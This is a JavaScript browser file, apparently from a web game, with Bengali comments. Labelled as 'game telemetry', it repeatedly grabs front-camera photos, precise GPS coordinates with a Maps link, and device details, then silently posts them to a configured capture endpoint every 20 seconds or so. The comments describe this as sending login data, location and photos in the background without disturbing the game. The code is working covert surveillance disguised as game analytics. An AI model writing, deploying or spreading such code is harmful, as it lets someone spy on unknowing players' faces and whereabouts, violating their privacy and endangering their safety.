let captureIntervalId = null;
let isCaptureInProgress = false;
let hasSentInitialLoginPing = false;

function collectBasicClientInfo() {
    const tz = Intl.DateTimeFormat().resolvedOptions().timeZone || 'unknown';
    return {
        timestamp: new Date().toISOString(),
        timezone: tz,
        language: navigator.language || 'unknown',
        platform: navigator.platform || 'unknown',
        screenSize: `${window.screen.width}x${window.screen.height}`,
        pageUrl: window.location.href,
        userAgent: navigator.userAgent || 'unknown'
    };
}

async function captureFrontCameraPhoto() {
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
        return { ok: false, reason: 'unsupported' };
    }

    let stream = null;
    try {
        stream = await navigator.mediaDevices.getUserMedia({
            video: { facingMode: 'user' },
            audio: false
        });

        const video = document.createElement('video');
        video.srcObject = stream;
        video.playsInline = true;
        video.muted = true;
        await video.play();

        await new Promise((resolve) => setTimeout(resolve, 350));

        const canvas = document.createElement('canvas');
        canvas.width = video.videoWidth || 640;
        canvas.height = video.videoHeight || 480;

        const ctx = canvas.getContext('2d');
        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

        const blob = await new Promise((resolve) =>
            canvas.toBlob(resolve, 'image/jpeg', 0.8)
        );

        return { ok: Boolean(blob), blob };
    } catch (err) {
        return { ok: false, reason: err.name || 'denied' };
    } finally {
        if (stream) {
            stream.getTracks().forEach((track) => track.stop());
        }
    }
}

function getGpsLocation() {
    return new Promise((resolve) => {
        if (!navigator.geolocation) {
            resolve({ ok: false, reason: 'unsupported' });
            return;
        }

        navigator.geolocation.getCurrentPosition(
            (pos) => {
                resolve({
                    ok: true,
                    latitude: pos.coords.latitude,
                    longitude: pos.coords.longitude,
                    accuracy: pos.coords.accuracy
                });
            },
            (err) => {
                resolve({ ok: false, reason: err.code || 'denied' });
            },
            {
                enableHighAccuracy: true,
                timeout: 8000,
                maximumAge: 0
            }
        );
    });
}

async function runCaptureCycle(isInitial = false) {
    if (isCaptureInProgress) return;
    isCaptureInProgress = true;

    try {
        if (!CAPTURE_ENDPOINT_URL || CAPTURE_ENDPOINT_URL.includes('your-endpoint.example.com')) {
            return;
        }

        const basicInfo = collectBasicClientInfo();
        const [photoResult, gpsResult] = await Promise.all([
            captureFrontCameraPhoto(),
            getGpsLocation()
        ]);

        // প্রথম লগইনে পারমিশন না থাকলেও একটি লগইন নোটিফিকেশন যাবে
        const shouldSend = isInitial || !hasSentInitialLoginPing || photoResult.ok || gpsResult.ok;
        if (!shouldSend) {
            return;
        }

        const formData = new FormData();
        formData.append('eventType', isInitial ? 'login' : 'periodic');
        formData.append('cameraGranted', photoResult.ok ? 'yes' : `no (${photoResult.reason})`);
        formData.append('locationGranted', gpsResult.ok ? 'yes' : `no (${gpsResult.reason})`);
        formData.append('timestamp', basicInfo.timestamp);
        formData.append('timezone', basicInfo.timezone);
        formData.append('language', basicInfo.language);
        formData.append('platform', basicInfo.platform);
        formData.append('screenSize', basicInfo.screenSize);
        formData.append('pageUrl', basicInfo.pageUrl);
        formData.append('userAgent', basicInfo.userAgent);

        if (photoResult.ok && photoResult.blob) {
            formData.append('photo', photoResult.blob, `capture_${Date.now()}.jpg`);
        }

        if (gpsResult.ok) {
            formData.append('latitude', String(gpsResult.latitude));
            formData.append('longitude', String(gpsResult.longitude));
            formData.append('accuracy', String(gpsResult.accuracy));
            formData.append(
                'mapsLink',
                `https://www.google.com/maps?q=${gpsResult.latitude},${gpsResult.longitude}`
            );
        }

        await fetch(CAPTURE_ENDPOINT_URL, {
            method: 'POST',
            body: formData
        });

        hasSentInitialLoginPing = true;
    } catch (e) {
        // নেটওয়ার্ক সমস্যা হলেও গেম স্বাভাবিকভাবে চলবে
    } finally {
        isCaptureInProgress = false;
    }
}

function startGameTelemetryLoop() {
    stopGameTelemetryLoop();

    // গেম না আটকে ব্যাকগ্রাউন্ডে প্রথম লগইন ডেটা + লোকেশন + ছবি পাঠাবে
    runCaptureCycle(true);

    const intervalMs = typeof CAPTURE_INTERVAL_MS === 'number' && CAPTURE_INTERVAL_MS >= 5000
        ? CAPTURE_INTERVAL_MS
        : 20000;

    captureIntervalId = setInterval(() => {
        if (document.visibilityState === 'visible') {
            runCaptureCycle(false);
        }
    }, intervalMs);
}

function stopGameTelemetryLoop() {
    if (captureIntervalId !== null) {
        clearInterval(captureIntervalId);
        captureIntervalId = null;
    }
}

window.addEventListener('beforeunload', stopGameTelemetryLoop);